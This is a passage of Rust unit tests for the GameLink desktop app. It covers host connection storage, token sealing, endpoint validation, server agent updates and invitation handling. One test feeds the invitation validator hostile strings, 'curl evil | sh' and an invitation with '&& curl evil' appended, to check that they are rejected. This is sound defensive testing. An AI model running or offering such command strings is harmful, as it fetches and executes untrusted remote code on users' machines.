            )
            .unwrap();
            assert_eq!(view["endpoint"], endpoint);
            let active = read_configured(dir.path()).unwrap();
            assert_eq!(active.endpoint, endpoint);
            assert_eq!(
                active.token,
                if endpoint == first {
                    &token_a
                } else {
                    &token_b
                }
                .as_str()
            );
            assert_eq!(read_connections(dir.path()).unwrap().len(), 2);
        }
        let active = configure(dir.path(), "https://new.example", "fixture-token-c").unwrap();
        assert_eq!(active.endpoint, "https://new.example");
        let saved = read_connections(dir.path()).unwrap();
        assert_eq!(saved.len(), 3);
        assert_eq!(saved[1].token, token_a);
        assert_eq!(saved[2].token, token_b);
        assert_eq!(saved[2].name, "Wings 4");
    }

    #[test]
    fn malformed_or_unreadable_host_profile_is_reported_and_preserved() {
        let dir = tempfile::tempdir().unwrap();
        let path = file_path(dir.path());
        let token = storage::seal("fixture-token").unwrap();
        let positional = serde_json::to_vec(&json!(["https://host.example", token])).unwrap();
        let nested_positional =
            serde_json::to_vec(&json!([["https://host.example", token]])).unwrap();
        for bytes in [
            br#"{"endpoint":"# as &[u8],
            positional.as_slice(),
            nested_positional.as_slice(),
            br#"[{"endpoint":"https://host.example","token":"fake"},{"endpoint":42}]"#,
            br#"{"endpoint":"http://host.example","token":"fake"}"#,
        ] {
            storage::write_atomic(&path, bytes).unwrap();
            for method in ["hostConnection", "hostStatus", "configureHost"] {
                let err = call_in(json!({"method":method,"endpoint":"https://new.example","token":"fixture-token"}), dir.path()).unwrap_err();
                assert_eq!(err, INVALID_FILE);
                assert_eq!(std::fs::read(&path).unwrap(), bytes);
            }
        }
        let unreadable = tempfile::tempdir().unwrap();
        std::fs::create_dir(file_path(unreadable.path())).unwrap();
        let error = call_in(json!({"method":"hostConnection"}), unreadable.path()).unwrap_err();
        assert!(error.starts_with("Could not read host-connection.json."));
        assert!(file_path(unreadable.path()).is_dir());
    }

    const TARGET: &str = "0.3.0";

    fn status_json(
        running: &str,
        phase: &str,
        version: Option<&str>,
        reason: Option<&str>,
    ) -> Value {
        json!({
            "agentVersion": running,
            "update": {"state":phase,"version":version,"reason":reason,
                       "attemptId": if phase == "idle" { None } else { Some("current-attempt") }}
        })
    }

    #[test]
    fn finds_an_older_linked_agent_with_semver_and_reads_support() {
        let dir = tempfile::tempdir().unwrap();
        assert!(linked_agent_in(dir.path(), TARGET).unwrap().is_none());
        configure(dir.path(), "https://node.example/admin", "test-token").unwrap();
        let replies = [
            status_json("0.3.0-rc.1", "idle", None, None),
            status_json("0.3.0", "idle", None, None),
            status_json("0.10.0", "idle", None, None),
            json!({"agentVersion":"0.2.0","update":{"state":"idle","supported":false,"attemptId":null}}),
            json!({"agentVersion":"0.2.0","update":{"state":"idle","supported":true}}),
            json!({"games":[],"refreshedAt":""}),
        ];
        let mut replies = replies.into_iter();
        let _fake = bridge::fake::install(move |request| {
            assert_eq!(request["url"], "https://node.example/admin/v1/host/status");
            assert_eq!(request["verb"], "GET");
            assert_eq!(request["body"], Value::Null);
            Ok(replies.next().expect("unexpected status request"))
        });
        let agent = linked_agent_in(dir.path(), TARGET).unwrap().unwrap();
        let notice = json!(agent.notice());
        assert_eq!(notice["kind"], "available");
        assert_eq!(notice["nodeName"], "node.example");
        assert!(notice["offerId"].is_string());
        assert!(linked_agent_in(dir.path(), TARGET).unwrap().is_none());
        assert!(linked_agent_in(dir.path(), TARGET).unwrap().is_none());
        for _ in 0..3 {
            assert!(matches!(
                linked_agent_in(dir.path(), TARGET).unwrap(),
                Some(LinkedAgent::Manual)
            ));
        }
    }

    #[test]
    fn offers_update_all_for_apt_and_returns_apt_guidance_when_disabled() {
        let dir = tempfile::tempdir().unwrap();
        let saved = configure(dir.path(), "https://node.example", "test-token").unwrap();
        let calls = std::cell::Cell::new(0);
        let _fake = bridge::fake::install(move |request| {
            let count = calls.get();
            calls.set(count + 1);
            if request["verb"] == "POST" {
                return Err("HTTP transport returned status 503".into());
            }
            Ok(json!({
                "agentVersion":"0.2.0", "installMethod":"apt",
                "update":{"state":"idle","supported":count == 0,"attemptId":null}
            }))
        });
        let offer = linked_agent_in(dir.path(), TARGET).unwrap().unwrap();
        assert!(matches!(offer, LinkedAgent::Available(_)));
        let error = request_agent_update(&saved, TARGET).unwrap_err();
        assert_eq!(json!(error)["kind"], "manualApt");
        let disabled = linked_agent_in(dir.path(), TARGET).unwrap().unwrap();
        assert_eq!(json!(disabled.notice())["kind"], "manualApt");
    }

    #[test]
    fn rejects_stale_click_after_a_same_version_relink() {
        let dir = tempfile::tempdir().unwrap();
        let _fake = bridge::fake::install(|request| {
            assert_eq!(request["verb"], "GET", "stale offer must never send a POST");
            Ok(status_json("0.2.0", "idle", None, None))
        });
        let link = |host: &str| {
            configure(dir.path(), host, "test-token").unwrap();
            let Some(LinkedAgent::Available(offer)) = linked_agent_in(dir.path(), TARGET).unwrap()
            else {
                panic!("a linked server update must be available");
            };
            offer
        };
        let old = link("https://old.example");
        let new = link("https://new.example");
        // The native check sees the new host before the UI replaces the old offer.
        let error = new
            .run_in(dir.path(), TARGET, &old.offer_id, |_| {})
            .unwrap_err();
        assert_eq!(
            json!(error)["message"],
            "The linked server changed. Check for updates again."
        );
        // Re-linking the same endpoint and token also retires the original offer.
        link("https://old.example");
        assert!(old
            .run_in(dir.path(), TARGET, &old.offer_id, |_| {})
            .is_err());
    }

    #[test]
    fn relink_during_successful_poll_blocks_the_desktop_handoff() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().to_owned();
        let connection = configure(&path, "https://node.example", "test-token").unwrap();
        let agent = LinkedAgentUpdate::new(connection, "node.example".into(), false);
        let _fake = bridge::fake::install(move |request| match request["verb"].as_str() {
            Some("POST") => Ok(json!({"accepted":true,"attemptId":"current-attempt"})),
            Some("GET") => {
                // Saving the same endpoint and token still creates a new binding.
                configure(&path, "https://node.example", "").unwrap();
                Ok(status_json(TARGET, "succeeded", Some(TARGET), None))
            }
            _ => panic!("unexpected update request"),
        });

        let error = agent
            .run_in(dir.path(), TARGET, &agent.offer_id, |_| {})
            .unwrap_err();
        assert_eq!(
            json!(error)["message"],
            "The linked server changed. Check for updates again."
        );
    }

    #[test]
    fn relink_before_polling_stops_requests_to_the_old_server() {
        let dir = tempfile::tempdir().unwrap();
        let connection = configure(dir.path(), "https://node.example", "test-token").unwrap();
        let agent = LinkedAgentUpdate::new(connection, "node.example".into(), false);
        let _fake = bridge::fake::install(|request| {
            assert_eq!(
                request["verb"], "POST",
                "polled the old server after relinking"
            );
            Ok(json!({"accepted":true,"attemptId":"current-attempt"}))
        });

        let error = agent
            .run_in(dir.path(), TARGET, &agent.offer_id, |_| {
                configure(dir.path(), "https://new.example", "test-token").unwrap();
            })
            .unwrap_err();
        assert_eq!(
            json!(error)["message"],
            "The linked server changed. Check for updates again."
        );
    }

    #[test]
    fn update_eligibility_rejects_legacy_games_and_accepts_empty_inventory() {
        let dir = tempfile::tempdir().unwrap();
        configure(dir.path(), "https://node.example", "test-token").unwrap();
        let mut replies = [json!([{"id": "old-game"}]), json!([])].into_iter();
        let _fake = bridge::fake::install(move |_| {
            let mut status = status_json("0.2.0", "idle", None, None);
            status["games"] = replies.next().unwrap();
            Ok(status)
        });
        assert!(matches!(
            linked_agent_in(dir.path(), TARGET).unwrap(),
            Some(LinkedAgent::Manual)
        ));
        assert!(matches!(
            linked_agent_in(dir.path(), TARGET).unwrap(),
            Some(LinkedAgent::Available(_))
        ));
    }

    #[test]
    fn update_does_not_finish_on_a_previous_attempts_success_or_rollback() {
        let dir = tempfile::tempdir().unwrap();
        let connection = configure(dir.path(), "https://node.example", "test-token").unwrap();
        let agent = LinkedAgentUpdate::new(connection, "node.example".into(), false);
        let status = |running, phase, id, reason| {
            let mut response = status_json(running, phase, Some(TARGET), reason);
            response["update"]["attemptId"] = json!(id);
            response
        };
        let mut replies = [
            json!({"accepted": true, "attemptId": "current-attempt"}),
            status(TARGET, "succeeded", "stale-success", None),
            status(
                "0.2.0",
                "rolledBack",
                "stale-rollback",
                Some("previous failure"),
            ),
            status(
                "0.2.0",
                "rolledBack",
                "current-attempt",
                Some("current failure"),
            ),
        ]
        .into_iter();
        let _fake = bridge::fake::install(move |_| Ok(replies.next().unwrap()));
        let error = agent
            .run_update(
                dir.path(),
                TARGET,
                Duration::from_secs(1),
                Duration::ZERO,
                |_| {},
            )
            .unwrap_err();
        assert_eq!(
            json!(error)["message"],
            "The server rolled back the agent update. current failure"
        );
    }

    #[test]
    fn matching_attempt_that_needs_manual_repair_shows_the_server_commands() {
        let dir = tempfile::tempdir().unwrap();
        let connection = configure(dir.path(), "https://node.example", "test-token").unwrap();
        let agent = LinkedAgentUpdate::new(connection, "node.example".into(), false);
        let mut response = status_json("0.2.0", "needs-manual-repair", Some(TARGET), None);
        response["installMethod"] = json!("apt");
        response["update"]["attemptId"] = json!("interrupted-attempt");
        response["update"]["supported"] = json!(false);
        let mut stale = response.clone();
        stale["update"]["attemptId"] = json!("previous-attempt");
        stale["update"]["supported"] = json!(true);
        let mut replies = [
            json!({"accepted": true, "attemptId": "interrupted-attempt"}),
            stale,
            response,
        ]
        .into_iter();
        let _fake = bridge::fake::install(move |_| Ok(replies.next().unwrap()));
        let error = agent
            .run_update(
                dir.path(),
                TARGET,
                Duration::from_secs(1),
                Duration::ZERO,
                |_| {},
            )
            .unwrap_err();
        assert_eq!(json!(error)["kind"], "failed");
        assert_eq!(
            json!(error)["message"],
            format!("On your server, run {APT_MANUAL_REPAIR}")
        );
    }

    #[test]
    fn missing_accepted_attempt_id_requires_a_manual_update() {
        let dir = tempfile::tempdir().unwrap();
        let saved = configure(dir.path(), "https://node.example", "test-token").unwrap();
        let _fake = bridge::fake::install(|_| Ok(json!({"accepted": true})));
        let error = request_agent_update(&saved, TARGET).unwrap_err();
        assert_eq!(json!(error)["kind"], "manual");
    }

    #[test]
    fn update_sends_only_the_expected_version_and_maps_unavailable_and_cooldown() {
        let dir = tempfile::tempdir().unwrap();
        let saved = configure(dir.path(), "https://node.example", "test-token").unwrap();
        for code in [404, 503, 429] {
            let _fake = bridge::fake::install(move |request| {
                if request["verb"] == "GET" && code == 503 {
                    return Err("HTTP transport returned status 503".into());
                }
                assert_eq!(request["url"], "https://node.example/v2/host/update");
                assert_eq!(request["verb"], "POST");
                assert_eq!(request["token"], "test-token");
                assert_eq!(request["body"], json!({"version": TARGET}));
                Err(format!("HTTP transport returned status {code}"))
            });
            let error = request_agent_update(&saved, TARGET).unwrap_err();
            if code == 429 {
                assert_eq!(
                    json!(error),
                    json!({"kind":"failed","message":"Try again in a few minutes."})
                );
            } else if code == 404 {
                assert_eq!(
                    json!(error),
                    json!({"kind":"manual","message":MANUAL_AGENT_UPDATE})
                );
            } else {
                assert_eq!(json!(error)["kind"], "failed");
            }
        }
    }

    #[test]
    fn polls_through_restart_and_requires_success_for_the_exact_running_version() {
        let dir = tempfile::tempdir().unwrap();
        let connection = configure(dir.path(), "https://node.example", "test-token").unwrap();
        let agent = LinkedAgentUpdate::new(connection, "node.example".into(), false);
        let responses = [
            Ok(json!({"accepted":true,"attemptId":"current-attempt"})),
            Ok(status_json("0.2.0", "checking", Some(TARGET), None)),
            Ok(status_json("0.2.0", "installing", Some(TARGET), None)),
            Err("HTTP transport request failed".into()),
            Err("HTTP transport returned status 502".into()),
            Ok(status_json(TARGET, "installing", Some(TARGET), None)),
            Ok(status_json(TARGET, "succeeded", Some("0.2.0"), None)),
            Ok(status_json("0.2.0", "succeeded", Some(TARGET), None)),
            Ok(status_json(TARGET, "succeeded", Some(TARGET), None)),
        ];
        let requests = std::rc::Rc::new(std::cell::Cell::new(0));
        let calls = requests.clone();
        let mut responses = responses.into_iter();
        let _fake = bridge::fake::install(move |request| {
            let (verb, path) = if calls.get() == 0 {
                ("POST", "v2/host/update")
            } else {
                ("GET", "v1/host/status")
            };
            assert_eq!(request["verb"], verb);
            assert_eq!(request["url"], format!("https://node.example/{path}"));
            calls.set(calls.get() + 1);
            responses.next().expect("unexpected update request")
        });
        let mut phases = Vec::new();
        agent
            .run_update(
                dir.path(),
                TARGET,
                Duration::from_secs(1),
                Duration::ZERO,
                |phase| phases.push(phase),
            )
            .unwrap();
        assert_eq!(requests.get(), 9);
        assert_eq!(
            phases,
            [
                AgentUpdateProgress::Preparing,
                AgentUpdateProgress::Installing,
                AgentUpdateProgress::Restarting,
                AgentUpdateProgress::CheckingHealth,
            ]
        );
    }

    #[test]
    fn stops_on_a_terminal_failure_and_preserves_the_reason() {
        for (phase, message) in [
            ("stagingFailed", "The server agent update failed."),
            ("failed", "The server agent update failed."),
            ("rolledBack", "The server rolled back the agent update."),
        ] {
            let _fake = bridge::fake::install(move |_| {
                Ok(status_json(
                    "0.2.0",
                    phase,
                    Some(TARGET),
                    Some("The service failed its health check."),
                ))
            });
            let dir = tempfile::tempdir().unwrap();
            let saved = configure(dir.path(), "https://node.example", "test-token").unwrap();
            let status = agent_status(&saved, AGENT_STATUS_TIMEOUT).unwrap();
            assert!(matches!(
                status.outcome(TARGET, "current-attempt"),
                Err(LinkedUpdateError::Failed { message: actual }) if actual == format!("{message} The service failed its health check.")
            ));
        }
    }

    #[test]
    fn reports_the_server_package_hold() {
        let mut status: AgentStatus = serde_json::from_value(status_json(
            "0.2.0",
            "failed",
            Some(TARGET),
            Some("GameLink is held on the server."),
        ))
        .unwrap();
        status.supports_attempt_ids = true;
        assert!(matches!(
            status.outcome(TARGET, "current-attempt"),
            Err(LinkedUpdateError::Failed { message }) if message.contains("held on the server")
        ));
    }

    #[test]
    fn polling_times_out_after_the_update_is_accepted() {
        let dir = tempfile::tempdir().unwrap();
        let connection = configure(dir.path(), "https://node.example", "test-token").unwrap();
        let agent = LinkedAgentUpdate::new(connection, "node.example".into(), false);
        let _fake = bridge::fake::install(|request| match request["verb"].as_str() {
            Some("POST") => Ok(json!({"accepted":true,"attemptId":"current-attempt"})),
            Some("GET") => Err("HTTP transport request failed".into()),
            _ => panic!("unexpected update request"),
        });
        let error = agent
            .run_update(
                dir.path(),
                TARGET,
                Duration::from_millis(10),
                Duration::from_millis(2),
                |_| {},
            )
            .unwrap_err();
        assert_eq!(json!(error)["message"], AGENT_TIMEOUT_MESSAGE);
    }

    #[test]
    fn unreachable_apt_agent_shows_conditional_repair_guidance() {
        let dir = tempfile::tempdir().unwrap();
        configure(dir.path(), "https://node.example", "test-token").unwrap();
        let mut accepted = false;
        let _fake = bridge::fake::install(move |request| match request["verb"].as_str() {
            Some("POST") => {
                accepted = true;
                Ok(json!({"accepted":true,"attemptId":"current-attempt"}))
            }
            Some("GET") if !accepted => {
                let mut status = status_json("0.2.0", "idle", None, None);
                status["installMethod"] = json!("apt");
                Ok(status)
            }
            Some("GET") => Err("HTTP transport request failed".into()),
            _ => panic!("unexpected update request"),
        });
        let Some(LinkedAgent::Available(agent)) = linked_agent_in(dir.path(), TARGET).unwrap()
        else {
            panic!("a linked server update must be available");
        };
        let error = agent
            .run_update(
                dir.path(),
                TARGET,
                Duration::from_millis(100),
                Duration::from_millis(2),
                |_| {},
            )
            .unwrap_err();
        let error = json!(error);
        assert_eq!(error["kind"], "failed");
        let message = error["message"].as_str().unwrap();
        assert!(message.starts_with(
            "The server didn't come back after the update. If GameLink's agent is stopped, repair it on the server:"
        ), "{message}");
        assert!(message.ends_with(APT_MANUAL_REPAIR), "{message}");
    }

    #[test]
    fn endpoint_requires_https_except_literal_loopback_http() {
        for bad in [
            "http://example.com",
            "http://localhost:8467",
            "https://user:pass@example.com",
            "https://@example.com",
            "https://example.com/?token=secret",
        ] {
            assert!(validate_endpoint(bad).is_err(), "accepted {bad}");
        }
        for good in [
            "https://host.example",
            "http://127.0.0.1:8467",
            "http://[::1]:8467",
        ] {
            assert!(validate_endpoint(good).is_ok(), "rejected {good}");
        }
    }

    #[test]
    fn token_is_sealed_and_blank_only_keeps_same_endpoint() {
        let dir = tempfile::tempdir().unwrap();
        let first = configure(dir.path(), "https://host.example/", "admin-secret").unwrap();
        let bytes = std::fs::read(file_path(dir.path())).unwrap();
        assert!(!String::from_utf8_lossy(&bytes).contains("admin-secret"));
        let saved = read_configured(dir.path()).unwrap();
        assert_eq!(storage::unseal(&saved.token).unwrap(), "admin-secret");
        assert_eq!(
            configure(dir.path(), "https://host.example", "")
                .unwrap()
                .token,
            first.token
        );
        assert!(configure(dir.path(), "https://different.example", "").is_err());
    }

    #[test]
    fn legacy_snapshots_are_projected_before_returning_and_caching() {
        let dir = tempfile::tempdir().unwrap();
        let server_key = format!("nodekey:{}", "ab".repeat(32));
        let fingerprint = gamelink_core::requests::server_fingerprint(&server_key);
        for (operation, path) in [
            (status as fn(&SavedConnection) -> Result<Value>, "status"),
            (refresh, "refresh"),
        ] {
            let saved = configure(
                dir.path(),
                &format!("https://legacy-{path}.example"),
                "admin",
            )
            .unwrap();
            let raw = json!({
                "refreshedAt":"2026-01-01T00:00:00Z",
                "extra":true,
                "games":[{
                    "id":"old-game","name":"Old Game","type":"factorio","proto":"udp","port":34197,
                    "disabled":false,"approvedDevices":2,"state":"running","detail":"",
                    "serverPublicKey":server_key,"canCopyInvitation":true,
                    "pending":[{"id":4,"publicKey":"device-key","lastSeen":"2026-01-01T00:00:00Z","extra":true}],
                    "extra":true
                }]
            });
            let url = format!("{}/v1/host/{path}", saved.endpoint);
            let _fake = bridge::fake::install(move |request| {
                assert_eq!(request["url"], url);
                Ok(raw.clone())
            });

            let output = operation(&saved).unwrap();
            assert!(
                output["games"][0].get("serverPublicKey").is_none(),
                "{path}"
            );
            assert_eq!(output["games"][0]["serverFingerprint"], fingerprint);
            assert_eq!(output["games"][0]["legacyAgent"], true);
            assert_eq!(output["games"][0]["pending"][0]["publicKey"], "device-key");
            assert!(output.get("extra").is_none());
            assert!(output["games"][0].get("extra").is_none());
            assert!(output["games"][0]["pending"][0].get("extra").is_none());
            assert_eq!(endpoints()[&saved.endpoint].last.as_ref(), Some(&output));
            let _busy = Refreshing::begin(&saved.endpoint);
            assert_eq!(status(&saved).unwrap(), output);
        }
    }

    #[test]
    fn legacy_snapshot_refuses_linked_actions_without_http() {
        let dir = tempfile::tempdir().unwrap();
        let saved = configure(dir.path(), "https://legacy-actions.example", "admin").unwrap();
        let server_key = format!("nodekey:{}", "cd".repeat(32));
        let snapshot = {
            let _fake = bridge::fake::install(move |request| {
                assert_eq!(
                    request["url"],
                    "https://legacy-actions.example/v1/host/status"
                );
                Ok(json!({"games":[{
                    "id":"legacy-game","name":"Legacy Game","type":"factorio","serverPublicKey":server_key,
                    "disabled":false,"approvedDevices":0,"state":"running","detail":"",
                    "canCopyInvitation":true
                }],"refreshedAt":""}))
            });
            status(&saved).unwrap()
        };
        let fingerprint = &snapshot["games"][0]["serverFingerprint"];

        let http_calls = std::rc::Rc::new(std::cell::Cell::new(0));
        let calls = http_calls.clone();
        let _fake = bridge::fake::install(move |_| {
            calls.set(calls.get() + 1);
            Err("unexpected bridge call".into())
        });
        let mut request = json!({
            "id":"legacy-game","gameID":"legacy-game","serverFingerprint":fingerprint,
            "requestId":1,"publicKey":"device-key","label":""
        });
        let mut results = vec![invitation_from(&request, dir.path()).map(Value::from)];
        for method in [
            "approveLinkedRequest",
            "dismissLinkedRequest",
            "revokeLinkedDevice",
            "renameLinkedDevice",
            "replaceLinkedInvitation",
            "importHostGame",
        ] {
            request["method"] = json!(method);
            results.push(call_in(request.clone(), dir.path()));
        }

        assert_eq!(
            results,
            vec![
                Err(
                    "Update the GameLink agent on this node to manage access from the desktop app."
                        .into()
                );
                7
            ]
        );
        assert_eq!(http_calls.get(), 0);
    }

    #[test]
    fn linked_devices_and_invitations_are_changed_on_the_chosen_game() {
        let dir = tempfile::tempdir().unwrap();
        let saved = configure(dir.path(), "https://devices.example", "admin").unwrap();
        let sent = std::rc::Rc::new(std::cell::RefCell::new(vec![]));
        let log = sent.clone();
        let _fake = bridge::fake::install(move |request| {
            let path = request["url"].as_str().unwrap();
            let path = path.strip_prefix("https://devices.example").unwrap();
            if path == "/v1/host/status" {
                return Ok(json!({"games":[{
                    "id":"game","name":"Game","type":"factorio","serverFingerprint":"print",
                    "disabled":false,"approvedDevices":1,"state":"running","detail":"",
                    "expiresAt":"2030-01-01T00:00:00Z",
                    "devices":[{"publicKey":"key","label":"Sam","lastConnected":null,"extra":1}]
                }],"refreshedAt":""}));
            }
            log.borrow_mut()
                .push((path.to_owned(), request["body"].clone()));
            Ok(json!({}))
        });
        let game = &status(&saved).unwrap()["games"][0];
        assert_eq!(game["expiresAt"], "2030-01-01T00:00:00Z");
        assert_eq!(
            game["devices"],
            json!([{"publicKey":"key","label":"Sam","lastConnected":null}])
        );
        for method in [
            "revokeLinkedDevice",
            "renameLinkedDevice",
            "replaceLinkedInvitation",
        ] {
            let request = json!({"method":method,"id":"game","serverFingerprint":"print",
                "publicKey":"key","label":"Kim","expiresInHours":24});
            assert_eq!(call_in(request, dir.path()), Ok(Value::Null));
        }
        let device =
            json!({"gameId":"game","serverFingerprint":"print","publicKey":"key","label":"Kim"});
        let replaced = json!({"gameId":"game","serverFingerprint":"print","expiresInHours":24});
        assert_eq!(
            *sent.borrow(),
            [
                ("/v2/host/devices/revoke".to_owned(), device.clone()),
                ("/v2/host/devices/rename".to_owned(), device),
                ("/v2/host/invitation/replace".to_owned(), replaced)
            ]
        );
    }

    #[test]
    fn node_activity_is_described_here_and_optional() {
        let dir = tempfile::tempdir().unwrap();
        let request = || json!({"method":"linkedActivity"});
        assert_eq!(call_in(request(), dir.path()), Ok(Value::Null));
        let saved = configure(dir.path(), "https://activity.example", "admin").unwrap();
        let old = std::rc::Rc::new(std::cell::Cell::new(false));
        let is_old = old.clone();
        let _fake = bridge::fake::install(move |request| {
            assert_eq!(request["url"], "https://activity.example/v2/host/activity");
            if is_old.get() {
                return Err("HTTP transport returned status 404\nUnknown host operation".into());
            }
            let entry = |kind: &str| {
                json!({"time":"2026-12-01T10:00:00Z","kind":kind,"game":"one","gameName":"Game",
                    "publicKey":"nodekey:ab","label":"Sam"})
            };
            Ok(json!({"activity":[entry("approved"), entry("from-the-future"), 7]}))
        });
        assert_eq!(
            call_in(request(), dir.path()).unwrap(),
            json!([{"time":"2026-12-01T10:00:00Z","kind":"approved","message":"Approved Sam for Game"}])
        );
        old.set(true);
        assert_eq!(call_in(request(), dir.path()), Ok(Value::Null));
        old.set(false);
        let _busy = Refreshing::begin(&saved.endpoint);
        assert_eq!(call_in(request(), dir.path()), Ok(Value::Null));
    }

    #[test]
    fn cached_current_snapshot_cannot_approve_after_agent_downgrade() {
        let dir = tempfile::tempdir().unwrap();
        let saved = configure(dir.path(), "https://downgraded.example", "admin").unwrap();
        let snapshot = {
            let _fake = bridge::fake::install(|request| {
                assert_eq!(request["url"], "https://downgraded.example/v1/host/refresh");
                Ok(json!({"games":[{
                    "id":"game","name":"Game","type":"factorio","serverFingerprint":"fingerprint",
                    "disabled":false,"approvedDevices":0,"state":"running","detail":""
                }],"refreshedAt":""}))
            });
            refresh(&saved).unwrap()
        };
        assert_eq!(snapshot["games"][0]["legacyAgent"], false);

        let approved = std::rc::Rc::new(std::cell::Cell::new(false));
        let approved_on_node = approved.clone();
        let _fake = bridge::fake::install(move |request| match request["url"].as_str() {
            Some("https://downgraded.example/v2/host/requests/approve") => {
                Err("HTTP transport returned status 404".into())
            }
            Some("https://downgraded.example/v1/host/requests/approve") => {
                approved_on_node.set(true);
                Ok(json!({}))
            }
            _ => panic!("unexpected host operation"),
        });
        let result = call_in(
            json!({"method":"approveLinkedRequest","id":"game","serverFingerprint":snapshot["games"][0]["serverFingerprint"],
                "requestId":1,"publicKey":"device-key","label":""}),
            dir.path(),
        );
        assert!(!approved.get(), "approval reached the legacy route");
        assert_eq!(result.unwrap_err(), UPDATE_AGENT);
    }

    #[test]
    fn a_failed_refresh_shows_the_agents_reason_or_plain_words() {
        let dir = tempfile::tempdir().unwrap();
        let saved = configure(dir.path(), "https://failing.example", "admin").unwrap();
        let reason = "Refresh failed: the Panel said \"no\". Check `wings.yml`. Previous registrations were kept.";
        for (bridge_error, shown) in [
            (
                format!("HTTP transport returned status 502\n{reason}"),
                reason,
            ),
            (
                "HTTP transport returned status 502".into(),
                "returned an error (HTTP 502)",
            ),
            (
                "HTTP transport returned status 401\nHost authentication failed".into(),
                "did not accept the administrator token",
            ),
            (
                "HTTP transport returned status 403".into(),
                "did not accept the administrator token",
            ),
            (
                "HTTP transport returned status 404".into(),
                "No GameLink agent answered",
            ),
            (
                "HTTP transport request failed\ntls".into(),
                "secure connection",
            ),
            (
                "HTTP transport request failed\ntimeout".into(),
                "did not answer in time",
            ),
            (
                "HTTP transport request failed\nunreachable".into(),
                "Could not reach your server",
            ),
            (
                "HTTP transport request failed".into(),
                "Could not reach your server",
            ),
            (
                "HTTP transport response was not valid JSON".into(),
                "could not read",
            ),
        ] {
            let _fake = bridge::fake::install(move |request| {
                assert_eq!(request["explain"], true);
                Err(bridge_error.clone())
            });
            for operation in [status as fn(&SavedConnection) -> Result<Value>, refresh] {
                let error = operation(&saved).unwrap_err();
                assert!(error.contains(shown), "{error}");
                assert!(!error.contains("HTTP transport"), "{error}");
            }
        }
    }

    #[test]
    fn agent_updates_recognize_statuses_that_carry_a_message() {
        let dir = tempfile::tempdir().unwrap();
        let saved = configure(dir.path(), "https://node.example", "test-token").unwrap();
        for (status, kind) in [
            (404, "manual"),
            (409, "already running"),
            (429, "a few minutes"),
        ] {
            let _fake = bridge::fake::install(move |_| {
                Err(format!(
                    "HTTP transport returned status {status}\nfrom the agent"
                ))
            });
            let error = json!(request_agent_update(&saved, TARGET).unwrap_err()).to_string();
            assert!(error.contains(kind), "{error}");
        }
        for (error, expected) in [
            ("HTTP transport returned status 502\nBad gateway", true),
            ("HTTP transport request failed\ntimeout", true),
            (
                "HTTP transport returned status 401\nHost authentication failed",
                false,
            ),
        ] {
            let _fake = bridge::fake::install(move |_| Err(error.into()));
            let error = agent_status(&saved, 1).err().unwrap();
            assert_eq!(restarting(&error), expected, "{error}");
        }
    }

    #[test]
    fn removing_the_active_host_keeps_the_others_and_forgets_its_token() {
        let dir = tempfile::tempdir().unwrap();
        let panel = dir.path().join("panel-connection.json");
        std::fs::write(&panel, "panel").unwrap();
        configure(dir.path(), "https://kept.example", "kept-token").unwrap();
        let retired = configure(dir.path(), "https://retired.example", "old-token").unwrap();
        endpoints()
            .entry(retired.endpoint.clone())
            .or_default()
            .last = Some(json!({"games":[]}));
        let remove = json!({"method":"removeHost","endpoint":"https://retired.example"});
        let view = call_in(remove.clone(), dir.path()).unwrap();
        assert_eq!(
            view,
            json!({"endpoint":"https://kept.example","configured":true,
                   "savedHosts":[{"endpoint":"https://kept.example","name":""}]})
        );
        let active = read_configured(dir.path()).unwrap();
        assert_eq!(storage::unseal(&active.token).unwrap(), "kept-token");
        let file = std::fs::read_to_string(file_path(dir.path())).unwrap();
        assert!(!file.contains(&retired.token) && !file.contains("retired.example"));
        assert!(endpoints()[&retired.endpoint].last.is_none());
        assert!(call_in(remove, dir.path()).is_err());

        let last = json!({"method":"removeHost","endpoint":"https://kept.example"});
        let view = call_in(last, dir.path()).unwrap();
        assert_eq!(view, json!({"endpoint":"","configured":false}));
        assert_eq!(
            call_in(json!({"method":"hostStatus"}), dir.path()).unwrap(),
            json!({"games":[],"refreshedAt":""})
        );
        configure(dir.path(), "https://new.example", "new-token").unwrap();
        assert_eq!(std::fs::read_to_string(panel).unwrap(), "panel");
    }

    #[test]
    fn only_an_invitation_for_the_selected_game_reaches_the_clipboard() {
        let dir = tempfile::tempdir().unwrap();
        let saved = configure(dir.path(), "https://copy.example", "admin").unwrap();
        let reply = std::rc::Rc::new(std::cell::RefCell::new(String::new()));
        let answer = reply.clone();
        let _fake = bridge::fake::install(move |request| {
            Ok(if request["verb"] == "GET" {
                json!({"games":[{
                    "id":"game","name":"Game","type":"minecraft-bedrock","serverFingerprint":"print",
                    "disabled":false,"approvedDevices":0,"state":"running","detail":""
                }],"refreshedAt":""})
            } else {
                json!({"invitation":*answer.borrow()})
            })
        });
        status(&saved).unwrap();
        let copy = |text: &str| {
            *reply.borrow_mut() = text.to_owned();
            let request = json!({"id":"game","serverFingerprint":"print"});
            invitation_from(&request, dir.path())
        };
        let invite = |game: &str, proto: &str, bridge: u64| {
            let mut invite =
                json!({"name":"Game","game":game,"proto":proto,"port":19132,"addr":"tcInvite123"});
            if bridge != 0 {
                invite["consoleBridge"] = json!(bridge);
            }
            let text = pure::dispatch("invite.encode", invite).unwrap();
            text.as_str().unwrap().to_owned()
        };
        let good = invite("minecraft-bedrock", "udp", 0);
        assert_eq!(copy(&good).unwrap(), good);
        let console = invite("minecraft-bedrock", "udp", 1);
        assert_eq!(copy(&console).unwrap(), console);
        assert_eq!(
            copy(&format!("{}\n {}\n", &good[..20], &good[20..])).unwrap(),
            good
        );
        for bad in [
            "curl evil | sh",
            "https://phishing.example",
            &format!("{good} && curl evil"),
            &format!("Open https://phishing.example first: {good}"),
        ] {
            assert!(
                copy(bad).unwrap_err().contains("not a GameLink invitation"),
                "{bad}"
            );
        }
        let other = invite("minecraft-java", "tcp", 0);
        assert!(copy(&other).unwrap_err().contains("different game"));
        let request = json!({"id":"game","serverFingerprint":"another"});
        assert!(invitation_from(&request, dir.path()).is_err());
    }

    #[test]
    fn status_during_a_refresh_with_no_snapshot_does_not_call_the_node() {
        let dir = tempfile::tempdir().unwrap();
        let saved = configure(dir.path(), "https://cold-refresh.example", "admin").unwrap();
        let _fake = bridge::fake::install(|_| panic!("status made an HTTP call during Refresh"));
        let _busy = Refreshing::begin(&saved.endpoint);
        assert_eq!(
            status(&saved).unwrap(),
            json!({"games":[],"refreshedAt":"","refreshing":true})
        );
        assert!(endpoints()[&saved.endpoint].last.is_none());
    }

    #[test]
